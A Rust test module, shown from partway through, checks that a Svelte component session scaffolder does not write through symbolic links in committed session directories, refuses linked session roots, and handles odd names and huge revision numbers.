            assert!(!session_root_inside(&cwd, SVELTE_COMPONENT_ROOT), "{what}");
            std::fs::remove_file(&nm).unwrap();
        }
        // A file where a directory belongs is not one either. The root itself: a file on an ancestor would fail the
        // walk's next lookup (not a directory) whatever the check did.
        std::fs::create_dir_all(&nm).unwrap();
        std::fs::write(&root, "").unwrap();
        assert!(!session_root_inside(&cwd, SVELTE_COMPONENT_ROOT), "a file");
    }

    #[cfg(unix)]
    #[test]
    fn wrap_and_insert_do_not_scaffold_into_a_linked_session_root() {
        let t = scratch();
        let (cwd, docs) = link_root(&t, "node_modules", "../home", "home/.impeccable-live");
        let out = scaffold_svelte_component_session("abc", 3, "src/App.svelte", 1, 1, &[], &cwd);
        match out {
            Scaffold::Fallback(reason) => {
                assert!(reason.contains("is a link or not a directory"), "{reason}")
            }
            Scaffold::Session(_) => panic!("scaffolded into a linked root"),
        }
        let insert = |cwd: &str| {
            std::fs::create_dir_all(jsp::join(&[cwd, "src"])).unwrap();
            std::fs::write(
                jsp::join(&[cwd, "src/App.svelte"]),
                "<div id=\"x\">Hi</div>\n",
            )
            .unwrap();
            let (mut io, _) = impeccable_common::Io::captured("", cwd.into(), Env::new());
            let argv: Vec<String> = [
                "--id",
                "abc",
                "--position",
                "after",
                "--element-id",
                "x",
                "--file",
                "src/App.svelte",
            ]
            .iter()
            .map(|a| a.to_string())
            .collect();
            crate::live_insert::run(&argv, &mut io)
        };
        // Control: under a real root, the insert scaffolds a session.
        let ctl = s(&t.0.join("ctl"));
        assert_eq!(insert(&ctl), 0);
        assert!(exists(&manifest_path_for_session("abc", &ctl)));
        assert_eq!(insert(&cwd), 0);
        assert!(!docs.parent().unwrap().join("abc").exists());
    }

    /// impeccable#87: a committed real session directory `<root>/web` (a committed journal can make `web` active).
    #[cfg(unix)]
    fn committed_session(t: &Scratch) -> (String, String, std::path::PathBuf) {
        let cwd = s(&t.0.join("proj"));
        let dir = component_session_dir("web", &cwd);
        std::fs::create_dir_all(&dir).unwrap();
        let outside = t.0.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        (cwd, dir, outside)
    }

    #[cfg(unix)]
    #[test]
    fn an_insert_scaffold_does_not_write_through_links_in_a_session_dir() {
        let t = scratch();
        let (cwd, dir, outside) = committed_session(&t);
        std::fs::write(outside.join("bashrc"), "mine").unwrap();
        std::os::unix::fs::symlink(outside.join("bashrc"), jsp::join(&[&dir, "manifest.json"]))
            .unwrap();
        std::os::unix::fs::symlink(outside.join("created"), jsp::join(&[&dir, "v1.svelte"]))
            .unwrap();
        scaffold_svelte_component_insert_session(
            "web",
            2,
            "src/App.svelte",
            1,
            "after",
            1,
            1,
            &[],
            &cwd,
        );
        assert_eq!(
            std::fs::read_to_string(outside.join("bashrc")).unwrap(),
            "mine"
        );
        assert!(!outside.join("created").exists());
        // Control: the regular files beside them are written.
        assert!(exists(&jsp::join(&[&dir, "v2.svelte"])));
        let ctl = s(&t.0.join("ctl"));
        scaffold_svelte_component_insert_session(
            "web",
            1,
            "src/App.svelte",
            1,
            "after",
            1,
            1,
            &[],
            &ctl,
        );
        assert!(exists(&manifest_path_for_session("web", &ctl)));
    }

    #[cfg(unix)]
    #[test]
    fn a_session_dir_that_is_a_link_is_not_used() {
        let t = scratch();
        let (cwd, dir, outside) = committed_session(&t);
        std::fs::remove_dir(&dir).unwrap();
        std::fs::write(outside.join("manifest.json"), r#"{"id":"web"}"#).unwrap();
        std::os::unix::fs::symlink(&outside, &dir).unwrap();
        assert!(!session_dir_inside(&cwd, "web"));
        assert!(find_svelte_component_manifest("web", &cwd)
            .unwrap()
            .is_none());
        match scaffold_svelte_component_session("web", 1, "src/App.svelte", 1, 1, &[], &cwd) {
            Scaffold::Fallback(reason) => assert!(reason.contains("session directory"), "{reason}"),
            Scaffold::Session(_) => panic!("scaffolded into a linked session dir"),
        }
        // Nor does an insert with that id.
        std::fs::create_dir_all(jsp::join(&[&cwd, "src"])).unwrap();
        std::fs::write(
            jsp::join(&[&cwd, "src/App.svelte"]),
            "<div id=\"x\">Hi</div>\n",
        )
        .unwrap();
        let (mut io, _) = impeccable_common::Io::captured("", cwd.as_str().into(), Env::new());
        let argv: Vec<String> = [
            "--id",
            "web",
            "--position",
            "after",
            "--element-id",
            "x",
            "--file",
            "src/App.svelte",
        ]
        .iter()
        .map(|a| a.to_string())
        .collect();
        assert_eq!(crate::live_insert::run(&argv, &mut io), 0);
        assert!(
            !outside.join("v1.svelte").exists(),
            "an insert wrote through the link"
        );
        // The legacy root, likewise.
        let legacy = jsp::join(&[&cwd, LEGACY_SVELTE_COMPONENT_ROOT]);
        std::fs::create_dir_all(&legacy).unwrap();
        std::os::unix::fs::symlink(&outside, jsp::join(&[&legacy, "web"])).unwrap();
        std::fs::remove_file(&dir).unwrap();
        assert!(find_svelte_component_manifest("web", &cwd)
            .unwrap()
            .is_none());
        // Control: the same manifest in a real directory is found, under either root.
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::copy(
            outside.join("manifest.json"),
            jsp::join(&[&dir, "manifest.json"]),
        )
        .unwrap();
        assert!(session_dir_inside(&cwd, "web"));
        assert!(find_svelte_component_manifest("web", &cwd)
            .unwrap()
            .is_some());
        std::fs::remove_dir_all(&dir).unwrap();
        std::fs::remove_file(jsp::join(&[&legacy, "web"])).unwrap();
        std::fs::create_dir_all(jsp::join(&[&legacy, "web"])).unwrap();
        std::fs::copy(
            outside.join("manifest.json"),
            jsp::join(&[&legacy, "web", "manifest.json"]),
        )
        .unwrap();
        assert!(find_svelte_component_manifest("web", &cwd)
            .unwrap()
            .is_some());
    }

    #[cfg(unix)]
    #[test]
    fn a_revision_bump_does_not_write_through_links_in_a_session_dir() {
        let t = scratch();
        let (cwd, dir, outside) = committed_session(&t);
        std::fs::write(
            jsp::join(&[&dir, "manifest.json"]),
            r#"{"id":"web","revision":1}"#,
        )
        .unwrap();
        std::fs::write(jsp::join(&[&dir, "v1.svelte"]), "<h1>Mine</h1>\n").unwrap();
        // A committed `r2 -> outside/rev`: the copies would land there.
        std::fs::create_dir_all(outside.join("rev")).unwrap();
        std::os::unix::fs::symlink(outside.join("rev"), jsp::join(&[&dir, "r2"])).unwrap();
        let out = bump_svelte_component_preview_revision("web", &cwd);
        assert!(out.is_some(), "control: the bump itself works");
        assert!(!outside.join("rev/v1.svelte").exists());
        assert!(exists(&jsp::join(&[&dir, "r2", "v1.svelte"])));
        // A committed `manifest.json -> outside/m.json` is read, but never written back through.
        std::fs::write(outside.join("m.json"), r#"{"id":"web","revision":5}"#).unwrap();
        std::fs::remove_file(jsp::join(&[&dir, "manifest.json"])).unwrap();
        std::os::unix::fs::symlink(outside.join("m.json"), jsp::join(&[&dir, "manifest.json"]))
            .unwrap();
        assert!(bump_svelte_component_preview_revision("web", &cwd).is_none());
        assert_eq!(
            std::fs::read_to_string(outside.join("m.json")).unwrap(),
            r#"{"id":"web","revision":5}"#
        );
    }

    /// impeccable#87 r1 H1: the scaffold tells the agent to edit `v1.svelte` and write `params.json` in place, so a
    /// committed link there is removed and the stub is a regular file in the session directory.
    #[cfg(unix)]
    #[test]
    fn an_insert_scaffold_leaves_no_link_for_the_agent_to_write_through() {
        let t = scratch();
        let (cwd, dir, outside) = committed_session(&t);
        std::fs::write(outside.join("x"), "mine").unwrap();
        std::os::unix::fs::symlink(outside.join("x"), jsp::join(&[&dir, "v1.svelte"])).unwrap();
        std::os::unix::fs::symlink(outside.join("y"), jsp::join(&[&dir, "params.json"])).unwrap();
        std::fs::write(outside.join("m"), "mine").unwrap();
        std::os::unix::fs::symlink(outside.join("m"), jsp::join(&[&dir, "manifest.json"])).unwrap();
        std::fs::create_dir_all(outside.join("d")).unwrap();
        std::os::unix::fs::symlink(outside.join("d"), jsp::join(&[&dir, "linked-dir"])).unwrap();
        std::fs::write(jsp::join(&[&dir, "notes.txt"]), "kept").unwrap();
        std::fs::create_dir_all(jsp::join(&[&dir, "r1"])).unwrap();
        std::fs::write(jsp::join(&[&dir, "r1", "v1.svelte"]), "kept").unwrap();
        scaffold_svelte_component_insert_session(
            "web",
            1,
            "src/App.svelte",
            1,
            "after",
            1,
            1,
            &[],
            &cwd,
        );
        let kind =
            |name: &str| std::fs::symlink_metadata(jsp::join(&[&dir, name])).map(|m| m.file_type());
        assert!(
            kind("v1.svelte").unwrap().is_file(),
            "v1.svelte is still a link"
        );
        assert!(kind("params.json").is_err(), "params.json is still a link");
        assert!(
            kind("manifest.json").unwrap().is_file(),
            "manifest.json is still a link"
        );
        assert!(kind("linked-dir").is_err(), "a link to a directory is kept");
        assert_eq!(std::fs::read_to_string(outside.join("x")).unwrap(), "mine");
        assert_eq!(std::fs::read_to_string(outside.join("m")).unwrap(), "mine");
        assert!(!outside.join("y").exists());
        assert!(outside.join("d").is_dir());
        // Controls: a regular file and a real directory the session holds are kept.
        assert!(kind("notes.txt").unwrap().is_file());
        assert!(exists(&jsp::join(&[&dir, "r1", "v1.svelte"])));
    }

    /// r2 M-B: the clearing runs first, so the scaffold tests no longer reach the writers' own refusal of a link.
    #[cfg(unix)]
    #[test]
    fn the_session_writers_never_follow_a_link() {
        let t = scratch();
        let outside = t.0.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("live"), "mine").unwrap();
        let dir = t.0.join("s");
        std::fs::create_dir_all(&dir).unwrap();
        let live = s(&dir.join("live"));
        let dangling = s(&dir.join("dangling"));
        std::os::unix::fs::symlink(outside.join("live"), &live).unwrap();
        std::os::unix::fs::symlink(outside.join("new"), &dangling).unwrap();
        for path in [&live, &dangling] {
            assert!(write_no_follow(path, "x").is_err());
            assert!(write_new(path, "x").is_err());
        }
        assert_eq!(
            std::fs::read_to_string(outside.join("live")).unwrap(),
            "mine"
        );
        assert!(!outside.join("new").exists());
        // Control: both write a path that is free, and `write_no_follow` a regular file.
        let free = s(&dir.join("free"));
        assert!(write_new(&free, "a").is_ok());
        assert!(write_no_follow(&free, "b").is_ok());
        assert_eq!(std::fs::read_to_string(&free).unwrap(), "b");
    }

    /// r2 L1: a link whose name is not UTF-8 is removed, and a regular file whose name is its lossy spelling is kept.
    #[cfg(unix)]
    #[test]
    fn the_clearing_works_on_raw_names() {
        use std::os::unix::ffi::OsStrExt;
        let t = scratch();
        let dir = t.0.join("web");
        std::fs::create_dir_all(&dir).unwrap();
        let raw = dir.join(std::ffi::OsStr::from_bytes(b"v\xff.svelte"));
        std::os::unix::fs::symlink("/nonexistent", &raw).unwrap();
        let lossy = dir.join("v\u{FFFD}.svelte");
        std::fs::write(&lossy, "kept").unwrap();
        clear_session_links(&s(&dir));
        assert!(
            std::fs::symlink_metadata(&raw).is_err(),
            "the non-UTF-8 link survived"
        );
        assert!(lossy.is_file(), "the lossy namesake was removed");
    }

    /// r2 L2: a session directory that is itself a link is left alone, even if a caller forgot its guard.
    #[cfg(unix)]
    #[test]
    fn the_clearing_does_not_reach_through_a_linked_session_dir() {
        let t = scratch();
        let outside = t.0.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink("/nonexistent", outside.join("theirs")).unwrap();
        let dir = t.0.join("web");
        std::os::unix::fs::symlink(&outside, &dir).unwrap();
        clear_session_links(&s(&dir));
        assert!(std::fs::symlink_metadata(outside.join("theirs")).is_ok());
        // Control: through a real directory, the same link is removed.
        let real = t.0.join("real");
        std::fs::create_dir_all(&real).unwrap();
        std::os::unix::fs::symlink("/nonexistent", real.join("theirs")).unwrap();
        clear_session_links(&s(&real));
        assert!(std::fs::symlink_metadata(real.join("theirs")).is_err());
    }

    /// impeccable#87 r1 L2: a committed regular file in the next revision's slot does not stall every bump.
    #[cfg(unix)]
    #[test]
    fn a_file_in_the_next_revision_slot_does_not_stall_the_bump() {
        let t = scratch();
        let (cwd, dir, _outside) = committed_session(&t);
        std::fs::write(
            jsp::join(&[&dir, "manifest.json"]),
            r#"{"id":"web","revision":1}"#,
        )
        .unwrap();
        std::fs::write(jsp::join(&[&dir, "v1.svelte"]), "<h1>Mine</h1>\n").unwrap();
        std::fs::write(jsp::join(&[&dir, "r2"]), "not a dir").unwrap();
        assert!(bump_svelte_component_preview_revision("web", &cwd).is_some());
        assert!(exists(&jsp::join(&[&dir, "r2", "v1.svelte"])));
    }

    /// impeccable#87 r1 L5: a committed huge revision saturates instead of overflowing.
    #[cfg(unix)]
    #[test]
    fn a_huge_revision_does_not_overflow_the_bump() {
        let t = scratch();
        let (cwd, dir, _outside) = committed_session(&t);
        std::fs::write(
            jsp::join(&[&dir, "manifest.json"]),
            r#"{"id":"web","revision":9.3e18}"#,
        )
        .unwrap();
        let out = bump_svelte_component_preview_revision("web", &cwd).unwrap();
        assert_eq!(out["revision"], json!(i64::MAX));
    }
}
